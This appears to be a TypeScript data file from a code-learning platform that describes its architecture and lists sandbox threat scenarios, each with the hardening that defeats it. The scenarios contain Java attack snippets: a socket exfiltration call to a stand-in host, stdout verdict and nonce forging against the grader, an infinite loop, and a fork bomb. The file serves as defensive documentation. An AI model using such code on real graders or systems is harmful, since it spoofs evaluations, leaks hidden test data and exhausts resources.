import type { PublicShowcaseResponse } from '@/types/api';

export type ArchitectureStageId = 'frontend' | 'backend' | 'sandbox' | 'ai';

export interface ArchitectureMetricTie {
  label: string;
  value: string;
}

export interface ArchitectureStageSpec {
  id: ArchitectureStageId;
  stepNumber: string;
  title: string;
  subtitle: string;
  badge: string;
  flow: readonly string[];
  guarantees: readonly string[];
  metricTies: readonly ArchitectureMetricTie[];
  boundaries: readonly string[];
}

export type ThreatScenarioId =
  'system-exit' | 'network-exfil' | 'verdict-forge' | 'infinite-loop' | 'fork-bomb';

export interface SandboxThreatScenario {
  id: ThreatScenarioId;
  label: string;
  attackVector: string;
  verdict: 'TIMEOUT' | 'SECURITY_VIOLATION' | 'RUNTIME_ERROR';
  badgeVariant: 'warning' | 'destructive';
  code: string;
  defenseFlags: readonly string[];
  explanation: string;
}

export function buildArchitectureStages(
  showcase: PublicShowcaseResponse,
): readonly ArchitectureStageSpec[] {
  return [
    {
      id: 'frontend',
      stepNumber: '01',
      title: 'React 19 Route-Split SPA',
      subtitle:
        'Route-split React.lazy SPA, 7 visualizer renderers, Monaco Java 21 Editor, responsive mobile drawer',
      badge: 'Client Runtime',
      flow: [
        'Public routes load a slim entry bundle while protected routes & Monaco Editor are code-split into on-demand chunks via React.lazy inside AppShell <Suspense>.',
        'useTracePlayer drives synchronized TraceEvent playback across 7 visualizer renderers paired line-by-line with Java 21 source.',
        'Monaco Java 21 Editor streams Sandbox and Challenge runs via SSE/polling while the responsive mobile drawer preserves navigation down to 390 px.',
      ],
      guarantees: [
        'Route-level React.lazy splitting avoids shipping Monaco Editor or Admin/Instructor bundles on initial public visits.',
        'Auth-aware navigation and RouteGuards preserve deep-link destinations across sign-in redirects.',
        'Supports Light and Dark Compiler-Trace Blueprint themes and honors prefers-reduced-motion.',
      ],
      metricTies: [
        { label: 'Live Visualizers', value: String(showcase.liveTraceCount) },
        { label: 'Renderers', value: '7 Paradigms' },
        { label: 'Code Splitting', value: 'React.lazy' },
      ],
      boundaries: [
        'frontend/src/features/public/ — PublicNavbar, LandingPage, PublicTracePlayground, AboutPage',
        'frontend/src/features/visualizer/ — 7 renderers (Array, String, DP, Backtracking, Tree, Graph, LinkedList)',
        'frontend/src/features/sandbox/ — Monaco Java 21 Editor + execution stream console',
      ],
    },
    {
      id: 'backend',
      stepNumber: '02',
      title: 'Spring Boot 3 Modular API',
      subtitle: `Flyway V1+V2 DDL, JWT RBAC/IDOR guards, ${showcase.liveTraceCount} deterministic TraceGenerators, ${showcase.totalAlgorithms} catalog entries`,
      badge: 'Core API',
      flow: [
        'SecurityConfig & com.algoviz.core.security enforce JWT bearer authentication, STUDENT / INSTRUCTOR / ADMIN RBAC, and cross-user IDOR guards.',
        `Flyway V1__init_schema.sql & V2__expand_algorithm_categories.sql apply relational DDL while CurriculumSeedRunner seeds ${showcase.totalAlgorithms} algorithms across ${showcase.categoryCount} categories, ${showcase.courseCount} courses, ${showcase.lessonCount} lessons, and ${showcase.challengeCount} challenges from backend/src/main/resources/curriculum/.`,
        `AlgorithmModuleService invokes ${showcase.liveTraceCount} deterministic TraceGenerators to return step-level snapshots without spawning containers.`,
      ],
      guarantees: [
        'Public endpoints (/api/v1/public/showcase and /api/v1/public/trace-preview) expose zero PII, emails, audit logs, or hidden test cases.',
        'POST /api/v1/public/trace-preview restricts unauthenticated previews to a strict 4-slug allowlist.',
        'OpenApiContractParityTest verifies DTO and endpoint parity with docs/API_SPECIFICATION.yaml.',
      ],
      metricTies: [
        { label: 'Catalog Entries', value: String(showcase.totalAlgorithms) },
        { label: 'TraceGenerators', value: String(showcase.liveTraceCount) },
        { label: 'Categories', value: String(showcase.categoryCount) },
      ],
      boundaries: [
        'backend/src/main/java/com/algoviz/core/config/SecurityConfig.java & com/algoviz/core/security/ — JWT filter, RBAC & IDOR guards',
        'backend/src/main/java/com/algoviz/algorithm/ — Deterministic TraceGenerators + 14-category curriculum catalog',
        'backend/src/main/resources/db/migration/ (V1+V2 DDL) & CurriculumSeedRunner — curriculum/ & rag/ seeding',
      ],
    },
    {
      id: 'sandbox',
      stepNumber: '03',
      title: 'Hardened Docker Java 21 Sandbox',
      subtitle:
        'sandbox-worker, --network=none, --read-only, seccomp-jvm21.json, TrustedChallengeEvaluator',
      badge: 'Isolation Boundary',
      flow: [
        'API dispatches code execution jobs over Redis so untrusted student Java 21 code never runs inside the Spring Boot JVM.',
        'sandbox-worker launches a disposable non-root algoviz-sbx-* container with --network=none, --read-only, --cap-drop=ALL, and seccomp-jvm21.json.',
        'TrustedChallengeEvaluator validates the per-run 256-bit SecureRandom nonce (__AV_END__:<nonce>) before grading test verdicts.',
      ],
      guarantees: [
        'Zero network egress (--network=none) and dropped Linux capabilities (--cap-drop=ALL) block exfiltration and privilege escalation.',
        'Cgroup caps (--memory=256m, --pids-limit=64, --cpus=0.5) bound memory/PIDs while SANDBOX_RUN_TIMEOUT_MS=3000 enforces the worker/container execution timeout.',
        'Hidden challenge test inputs and expected outputs never leave the trusted backend/worker boundary.',
      ],
      metricTies: [
        { label: 'Guarded Challenges', value: String(showcase.challengeCount) },
        { label: 'Time / Memory Cap', value: '3000 ms / 256 MB' },
        { label: 'PID Ceiling', value: '64 Processes' },
      ],
      boundaries: [
        'sandbox-worker/src/main/java/com/algoviz/sandbox/DockerCommandBuilder.java — Hardened container flags & limits clamping',
        'sandbox-worker/src/main/java/com/algoviz/sandbox/TrustedChallengeEvaluator.java — Nonce verification & verdict grading',
        'sandbox-worker/docker/seccomp-jvm21.json — JVM 21 syscall filter (default SCMP_ACT_ERRNO EPERM)',
      ],
    },
    {
      id: 'ai',
      stepNumber: '04',
      title: `Gemini + ${showcase.ragDocumentCount}-Doc RAG & Redis Cache`,
      subtitle:
        'prompt-injection sanitization, non-spoiler HINT redaction, Redis ai:cache:* & ai:quota:*, FallbackAiTutorProvider',
      badge: 'AI Governance',
      flow: [
        'AiTutorServiceImpl enforces prompt-injection sanitization, length bounding, and non-spoiler HINT-mode redaction rules.',
        `The RAG retriever grounds context across ${showcase.ragDocumentCount} DSA documents in backend/src/main/resources/curriculum/rag/ and checks Redis ai:cache:* before calling GeminiAiTutorProvider.`,
        'If GeminiAiTutorProvider is unavailable, disabled, or rate-limited, FallbackAiTutorProvider delivers deterministic Socratic guidance seamlessly.',
      ],
      guarantees: [
        'Redis ai:cache:* hits return cached explanations immediately without decrementing Redis ai:quota:* daily counters.',
        'HINT mode strips full solution code blocks so challenge learners receive Socratic nudges instead of spoilers.',
        'Admin Console dynamically governs daily user/global quotas and logs changes to the audit trail.',
      ],
      metricTies: [
        { label: 'RAG Documents', value: String(showcase.ragDocumentCount) },
        { label: 'Cache Keyspace', value: 'ai:cache:*' },
        { label: 'Fallback Engine', value: 'FallbackAiTutorProvider' },
      ],
      boundaries: [
        'backend/src/main/java/com/algoviz/ai/service/AiTutorServiceImpl.java — Sanitizer, HINT redaction, Redis ai:cache:* & ai:quota:*',
        'backend/src/main/java/com/algoviz/ai/service/GeminiAiTutorProvider.java & FallbackAiTutorProvider.java — Primary & fallback engines',
        'backend/src/main/resources/curriculum/rag/ — Seeded DSA RAG knowledge corpus',
      ],
    },
  ];
}

export const SANDBOX_THREAT_SCENARIOS: readonly SandboxThreatScenario[] = [
  {
    id: 'system-exit',
    label: 'System.exit(0) Termination',
    attackVector: 'Premature JVM Shutdown',
    verdict: 'SECURITY_VIOLATION',
    badgeVariant: 'destructive',
    code: `public class Solution {
    public int[] twoSum(int[] nums, int target) {
        System.exit(0); // Attempt to abort runner early with exit code 0
        return new int[]{0, 1};
    }
}`,
    defenseFlags: [
      '_AlgoVizRunner nonce',
      '__AV_END__:<nonce>',
      'TrustedChallengeEvaluator',
      '--cap-drop=ALL',
    ],
    explanation:
      'Terminating early prevents _AlgoVizRunner from executing all test cases and emitting the signed __AV_END__:<nonce> footer. TrustedChallengeEvaluator rejects incomplete runs with SECURITY_VIOLATION.',
  },
  {
    id: 'network-exfil',
    label: 'Outbound Socket Exfiltration',
    attackVector: 'Hidden Test Data Exfiltration',
    verdict: 'RUNTIME_ERROR',
    badgeVariant: 'warning',
    code: `import java.net.Socket;

public class Solution {
    public int[] twoSum(int[] nums, int target) throws Exception {
        try (Socket sock = new Socket("collect.example.invalid", 443)) {
            sock.getOutputStream().write(target);
        }
        return new int[]{0, 1};
    }
}`,
    defenseFlags: [
      '--network=none',
      '--cap-drop=ALL',
      '--security-opt=no-new-privileges:true',
      'seccomp-jvm21.json (EPERM)',
    ],
    explanation:
      'Containers launch with --network=none and --cap-drop=ALL, eliminating external network interfaces and raw capabilities. seccomp-jvm21.json uses defaultAction SCMP_ACT_ERRNO (EPERM), blocking socket/connect syscalls so Socket throws SocketException and grades RUNTIME_ERROR.',
  },
  {
    id: 'verdict-forge',
    label: 'Stdout Verdict Forge / Nonce Spoof',
    attackVector: 'Harness Channel Spoofing',
    verdict: 'SECURITY_VIOLATION',
    badgeVariant: 'destructive',
    code: `import java.io.*;

public class Solution {
    public int[] twoSum(int[] nums, int target) throws Exception {
        // System.out is sealed to OutputStream.nullOutputStream() (spoofs dropped -> WRONG_ANSWER)
        System.out.println("__AV_CASE__:fake-nonce:1:OK:WzAsMV0=");
        // Direct FD write + halt(0) cannot forge the 256-bit SecureRandom nonce
        new PrintStream(new FileOutputStream(FileDescriptor.out)).println("__AV_END__:fake-nonce");
        Runtime.getRuntime().halt(0);
        return new int[]{};
    }
}`,
    defenseFlags: [
      'OutputStream.nullOutputStream()',
      '_AlgoVizRunner nonce',
      'MessageDigest.isEqual()',
      'TrustedChallengeEvaluator',
    ],
    explanation:
      '_AlgoVizRunner seals System.out with OutputStream.nullOutputStream() before calling Solution, so System.out.println spoofs are silently ignored (resulting in WRONG_ANSWER when returning normally). Direct FileDescriptor.out tampering + early halt fails constant-time MessageDigest.isEqual() nonce verification in TrustedChallengeEvaluator and grades SECURITY_VIOLATION.',
  },
  {
    id: 'infinite-loop',
    label: 'Infinite Loop O(∞)',
    attackVector: 'CPU Starvation / Worker Hang',
    verdict: 'TIMEOUT',
    badgeVariant: 'warning',
    code: `public class Solution {
    public int[] twoSum(int[] nums, int target) {
        while (true) {
            // Unbounded busy loop attempting to exhaust worker threads
        }
    }
}`,
    defenseFlags: ['SANDBOX_RUN_TIMEOUT_MS=3000', '--cpus=0.5', 'docker rm -f algoviz-sbx-*'],
    explanation:
      'SandboxJobProcessor enforces SANDBOX_RUN_TIMEOUT_MS=3000 (clamped between 500 ms and 10000 ms via in-container timeout and worker process deadline) alongside --cpus=0.5 throttling. On deadline expiry, the container is forcibly removed and TrustedChallengeEvaluator reports TIMEOUT.',
  },
  {
    id: 'fork-bomb',
    label: 'Fork Bomb / Memory Exhaustion',
    attackVector: 'PID & Heap Exhaustion',
    verdict: 'RUNTIME_ERROR',
    badgeVariant: 'warning',
    code: `public class Solution {
    public int[] twoSum(int[] nums, int target) {
        byte[] heapSpike = new byte[512 * 1024 * 1024]; // Exceeds 256 MB cap
        while (true) {
            new Thread(() -> {}).start(); // Bounded by 64 PID ceiling
        }
    }
}`,
    defenseFlags: [
      '--pids-limit=64',
      '--memory=256m',
      '--memory-swap=256m',
      '--cpus=0.5',
      'seccomp-jvm21.json',
    ],
    explanation:
      'seccomp-jvm21.json allows fork/vfork/non-namespace clone for normal JVM threads (while blocking CLONE_NEW* namespace flags with EPERM). Hard cgroup caps (--pids-limit=64, --memory=256m, --memory-swap=256m, --cpus=0.5) bound exhaustion, triggering cgroup OOM (exit 137) or thread/OutOfMemoryError failures graded as RUNTIME_ERROR.',
  },
];
